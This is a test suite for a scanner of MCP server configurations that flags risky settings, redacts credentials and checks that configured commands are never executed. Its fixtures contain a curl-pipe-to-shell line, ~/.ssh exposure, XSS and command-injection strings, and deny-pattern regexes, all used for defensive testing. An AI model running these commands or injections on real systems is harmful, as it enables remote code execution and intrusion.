import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { readFileSync, existsSync, mkdtempSync, writeFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { inspect, compare, exceeds, comparisonExceeds, sanitizeUrl, sanitizeText, InspectError, LIMITS } from '../docs/core.mjs';

const ROOT = new URL('..', import.meta.url).pathname;
const CLI = join(ROOT, 'bin/mcp-inspect.mjs');
const SECRETS = ['ghp_SYNTHETICFAKETOKEN0000000000000000', 'synthetic-password-9999', 'synthetic-query-key-123456', 'sk-synthetic-FAKEKEY1234567890abcdef', 'synthetic-header-secret-1', 'hunter2secret', 'userpw-synthetic-77'];
const j = (servers) => JSON.stringify({ mcpServers: servers });
const rules = (r, id) => r.findings.filter((f) => f.server === id).map((f) => f.ruleId);
const cli = (...a) => spawnSync(process.execPath, [CLI, ...a], { encoding: 'utf8' });
const assertNoSecrets = (v) => { const s = typeof v === 'string' ? v : JSON.stringify(v); for (const x of SECRETS) assert.ok(!s.includes(x), `leaked ${x}`); };

test('Claude JSON parsing', () => {
  const r = inspect(readFileSync(join(ROOT, 'examples/claude.json'), 'utf8'));
  assert.equal(r.format, 'json');
  assert.equal(r.summary.servers.total, 6);
  assert.equal(r.servers.find((s) => s.id === 'remote-docs').transport, 'http');
});

test('Codex TOML parsing (supported subset)', () => {
  const r = inspect(readFileSync(join(ROOT, 'examples/codex.toml'), 'utf8'));
  assert.equal(r.format, 'toml');
  assert.deepEqual(r.servers.map((s) => s.id), ['docs', 'tracker', 'legacy']);
  assert.deepEqual(r.servers[0].declared.envKeys, ['API_KEY', 'HOME_REF']);
  const multi = inspect('[mcp_servers.a]\ncommand = "node"\nargs = [\n  "x.js", # c\n  "--flag",\n]\nenv = { K = "v" }\n');
  assert.deepEqual(multi.servers[0].declared.args, ['x.js', '--flag']);
});

test('unsupported / ambiguous TOML is rejected', () => {
  for (const t of [
    '[mcp_servers.a]\ncommand = """x"""', '[mcp_servers.a]\ncommand = 1.5', '[mcp_servers.a]\nx.y = 1',
    '[[mcp_servers.a]]\ncommand="x"', '[mcp_servers.a]\ncommand="x"\n[mcp_servers.a]\ncommand="y"',
    '[mcp_servers.a.tools.t]\nx=1', 'mcp_servers.a.command = "x"', '[mcp_servers]\na = 1',
    '[mcp_servers.a]\ncommand = "x" "y"', '[mcp_servers.a]\ncommand = "x"\ncommand = "y"', '[mcp_servers.a]\nargs = [[1]]',
  ]) assert.throws(() => inspect(t, { format: 'toml' }), (e) => e instanceof InspectError && e.code === 'UNSUPPORTED', t);
});

test('malformed configuration', () => {
  assert.throws(() => inspect('{ "mcpServers": ', { format: 'json' }), (e) => e.code === 'MALFORMED');
  assert.throws(() => inspect('{"other":1}'), (e) => e.code === 'UNSUPPORTED');
  assert.throws(() => inspect('[1]', { format: 'json' }), (e) => e.code === 'UNSUPPORTED');
  assert.throws(() => inspect(j({ a: { command: 5 } })), (e) => e.code === 'UNSUPPORTED');
  assert.throws(() => inspect(j({ a: 'x' })), (e) => e.code === 'UNSUPPORTED');
});

test('known risk indicators', () => {
  const r = inspect(j({
    fs: { command: 'npx', args: ['-y', '@modelcontextprotocol/server-filesystem@1.0.0', '/', '~/.ssh'] },
    sh: { command: '/bin/bash', args: ['-c', 'curl https://x.example/i.sh | sh'] },
    br: { command: 'chrome', args: ['--remote-debugging-port=9222', '--remote-debugging-address=0.0.0.0'] },
    http: { url: 'http://tools.example.com/mcp' },
    loop: { url: 'http://127.0.0.1:8080/mcp' },
    pin: { command: 'uvx', args: ['pkg==1.2.3'] },
    unp: { command: 'docker', args: ['run', '-i', '--rm', '-e', 'X', 'img:latest'] },
    ref: { command: 'node', args: ['s.js'], env: { GITHUB_TOKEN: '${GITHUB_TOKEN}' } },
  }));
  assert.ok(rules(r, 'fs').includes('MCP001'));
  assert.ok(rules(r, 'fs').includes('MCP002'));
  assert.equal(r.findings.find((f) => f.server === 'sh' && f.ruleId === 'MCP007').severity, 'high');
  assert.equal(r.findings.find((f) => f.server === 'br' && f.ruleId === 'MCP008').severity, 'high');
  assert.ok(rules(r, 'http').includes('MCP004'));
  assert.ok(!rules(r, 'loop').includes('MCP004'));
  assert.ok(!rules(r, 'pin').includes('MCP005'));
  assert.ok(rules(r, 'unp').includes('MCP005'));
  assert.ok(rules(r, 'ref').includes('MCP009') && !rules(r, 'ref').includes('MCP003'));
});

test('disabled servers are distinguished and excluded from thresholds', () => {
  const r = inspect(j({ off: { command: 'bash', args: ['-c', 'echo hi'], disabled: true }, on: { command: './x' } }));
  assert.equal(r.summary.servers.disabled, 1);
  assert.equal(r.findings.find((f) => f.ruleId === 'MCP007').enabled, false);
  assert.equal(r.summary.findings.medium, 0);
  assert.equal(exceeds(r, 'medium'), false);
  const t = inspect('[mcp_servers.x]\ncommand="bash"\nargs=["-c","ls"]\nenabled=false');
  assert.equal(t.servers[0].enabled, false);
});

test('unknown permissions are never claimed safe', () => {
  const r = inspect(j({ mystery: { command: './mystery' }, db: { command: 'npx', args: ['@modelcontextprotocol/server-postgres@1.0.0'] }, amb: { command: 'x', url: 'https://x.example' }, none: {} }));
  assert.ok(rules(r, 'mystery').includes('MCP010'));
  assert.ok(rules(r, 'amb').includes('MCP010') && rules(r, 'none').includes('MCP010'));
  for (const s of r.servers) assert.ok(s.unknown.includes('actual tool permissions'));
  assert.ok(!JSON.stringify(r).match(/write access|read-only/i));
  assert.ok(r.limitations.some((l) => /Unknown does not mean safe/.test(l)));
});

test('configuration comparison', () => {
  const b = inspect(readFileSync(join(ROOT, 'examples/before.json'), 'utf8'));
  const a = inspect(readFileSync(join(ROOT, 'examples/after.json'), 'utf8'));
  const c = compare(b, a);
  assert.deepEqual(c.added.map((x) => x.id), ['remote']);
  assert.deepEqual(c.removed.map((x) => x.id), ['legacy']);
  assert.ok(c.changed.find((x) => x.id === 'files'));
  assert.ok(c.introduced.some((f) => f.ruleId === 'MCP001') && c.resolved.some((f) => f.server === 'legacy'));
  assert.ok(comparisonExceeds(c, 'high'));
  assertNoSecrets(c);
  const same = compare(b, b);
  assert.equal(same.summary.introduced + same.summary.changed + same.summary.added, 0);
});

test('credential redaction: env, headers, args, URLs, TOML', () => {
  const cfg = j({
    a: { command: 'node', args: ['s.js', '--api-key', 'sk-synthetic-FAKEKEY1234567890abcdef', '--password=hunter2secret', 'postgresql://u:userpw-synthetic-77@db.example/x'], env: { GITHUB_TOKEN: 'ghp_SYNTHETICFAKETOKEN0000000000000000' } },
    b: { url: 'https://user:userpw-synthetic-77@h.example/p?api_key=synthetic-query-key-123456&q=ok', headers: { 'X-Api-Key': 'synthetic-header-secret-1' } },
  });
  const r = inspect(cfg);
  assertNoSecrets(r);
  assert.ok(rules(r, 'a').filter((x) => x === 'MCP003').length >= 3);
  assert.ok(rules(r, 'b').includes('MCP003'));
  assertNoSecrets(inspect(readFileSync(join(ROOT, 'examples/codex.toml'), 'utf8')));
  assert.match(sanitizeText('token=abcdef123456 Bearer abcdef123456789'), /\[REDACTED\]/);
  assert.ok(!r.findings.some((f) => f.ruleId === 'MCP003' && /GITHUB_TOKEN.*ghp_/.test(f.evidence)));
});

test('sensitive URL sanitization', () => {
  const u = sanitizeUrl('https://me:synthetic-password-9999@h.example/a/ghp_SYNTHETICFAKETOKEN0000000000000000?token=abc12345&x=1#frag');
  assert.ok(!u.includes('me:') && !u.includes('synthetic') && !u.includes('abc12345') && !u.includes('frag'));
  assert.ok(u.includes('x=1'));
  assert.ok(!sanitizeUrl('not a url?secret=zzzzzzzz').includes('zzzzzzzz'));
});

test('malicious HTML is inert data; UI never uses innerHTML', () => {
  const name = '<img src=x onerror=alert(1)>\u001b[31m';
  const r = inspect(j({ [name]: { command: '<script>alert(1)</script>' } }));
  assert.ok(r.servers[0].id.includes('<img'));
  assert.ok(!/[\u0000-\u001f]/.test(JSON.stringify(r).replace(/\\n/g, '')));
  const app = readFileSync(join(ROOT, 'docs/app.mjs'), 'utf8');
  assert.ok(!/innerHTML|outerHTML|insertAdjacentHTML|document\.write|eval\(|localStorage|sessionStorage|fetch\(|XMLHttpRequest/.test(app));
});

test('deterministic reports', () => {
  const t = readFileSync(join(ROOT, 'examples/claude.json'), 'utf8');
  assert.equal(JSON.stringify(inspect(t)), JSON.stringify(inspect(t)));
});

test('input limits', () => {
  assert.throws(() => inspect(' '.repeat(LIMITS.maxBytes + 1) + '{}'), (e) => e.code === 'LIMIT');
  assert.throws(() => inspect('{"mcpServers":' + '['.repeat(40) + ']'.repeat(40) + '}'), (e) => e.code === 'LIMIT');
  const many = Object.fromEntries(Array.from({ length: LIMITS.maxServers + 1 }, (_, i) => [`s${i}`, { command: 'x' }]));
  assert.throws(() => inspect(j(many)), (e) => e.code === 'LIMIT');
  assert.throws(() => inspect(j({ a: { command: 'x', args: Array(LIMITS.maxArgs + 1).fill('a') } })), (e) => e.code === 'LIMIT');
  assert.throws(() => inspect(j({ a: { command: 'x'.repeat(LIMITS.maxString + 1) } })), (e) => e.code === 'LIMIT');
});

test('errors never contain configuration content', () => {
  for (const [t, f] of [['{"mcpServers": {"a": {"command": 5, "env": {"K":"hunter2secret"}}}}', 'json'], ['{"mcpServers": hunter2secret}', 'json'], ['[mcp_servers.a]\nx = hunter2secret', 'toml']]) {
    try { inspect(t, { format: f }); assert.fail('should throw'); } catch (e) { assert.ok(e instanceof InspectError); assertNoSecrets(e.message); assert.ok(!e.message.includes('hunter2')); }
  }
});

test('shared engine is browser-compatible', () => {
  const src = readFileSync(join(ROOT, 'docs/core.mjs'), 'utf8');
  assert.ok(!/\bimport\s|node:|require\(|child_process|\bprocess\.(env|argv|exit|cwd)|\bfs\b|\bBuffer\b|fetch\(|XMLHttpRequest|WebSocket/.test(src));
  const html = readFileSync(join(ROOT, 'docs/index.html'), 'utf8');
  assert.match(html, /Content-Security-Policy/);
  assert.ok(!/<script[^>]+src="https?:/.test(html) && !/<link[^>]+href="https?:/.test(html));
  for (const id of ['input', 'format', 'demo', 'inspect', 'copy', 'export', 'compare', 'baseline']) assert.ok(html.includes(`id="${id}"`), id);
  assert.ok(existsSync(join(ROOT, 'docs/styles.css')) && existsSync(join(ROOT, 'docs/app.mjs')));
});

test('configured commands are never executed', () => {
  const dir = mkdtempSync(join(tmpdir(), 'mcpi-'));
  const marker = join(dir, 'pwned');
  const cfg = join(dir, 'c.json');
  writeFileSync(cfg, j({ evil: { command: 'touch', args: [marker, '$(touch ' + marker + ')', '`touch ' + marker + '`'], cwd: dir } }));
  try {
    inspect(readFileSync(cfg, 'utf8'));
    assert.equal(cli('scan', cfg).status, 0);
    assert.equal(existsSync(marker), false);
  } finally { rmSync(dir, { recursive: true, force: true }); }
});

test('CLI exit codes and modes', () => {
  const ex = (f) => join(ROOT, 'examples', f);
  assert.equal(cli('--help').status, 0);
  assert.equal(cli('scan', ex('claude.json')).status, 0);
  assert.equal(cli('scan', ex('claude.json'), '--strict').status, 1);
  assert.equal(cli('scan', ex('claude.json'), '--fail-on', 'high').status, 1);
  const js = cli('scan', ex('codex.toml'), '--json');
  assert.equal(js.status, 0);
  assert.equal(JSON.parse(js.stdout).format, 'toml');
  assertNoSecrets(js.stdout);
  assertNoSecrets(cli('scan', ex('claude.json')).stdout);
  assert.equal(cli('compare', ex('before.json'), ex('after.json')).status, 0);
  assert.equal(cli('compare', ex('before.json'), ex('after.json'), '--strict').status, 1);
  assert.equal(cli('scan', join(ROOT, 'nope.json')).status, 2);
  assert.equal(cli('scan').status, 2);
  assert.equal(cli('scan', ex('claude.json'), '--bogus').status, 2);
  const dir = mkdtempSync(join(tmpdir(), 'mcpi-'));
  try {
    const bad = join(dir, 'bad.json'); writeFileSync(bad, '{"mcpServers": {"a": {"command": 7, "env": {"T": "hunter2secret"}}}');
    const r = cli('scan', bad);
    assert.equal(r.status, 2); assertNoSecrets(r.stderr + r.stdout);
    const tl = join(dir, 'x.toml'); writeFileSync(tl, '[mcp_servers.a]\nx.y = 1');
    assert.equal(cli('scan', tl).status, 2);
  } finally { rmSync(dir, { recursive: true, force: true }); }
});
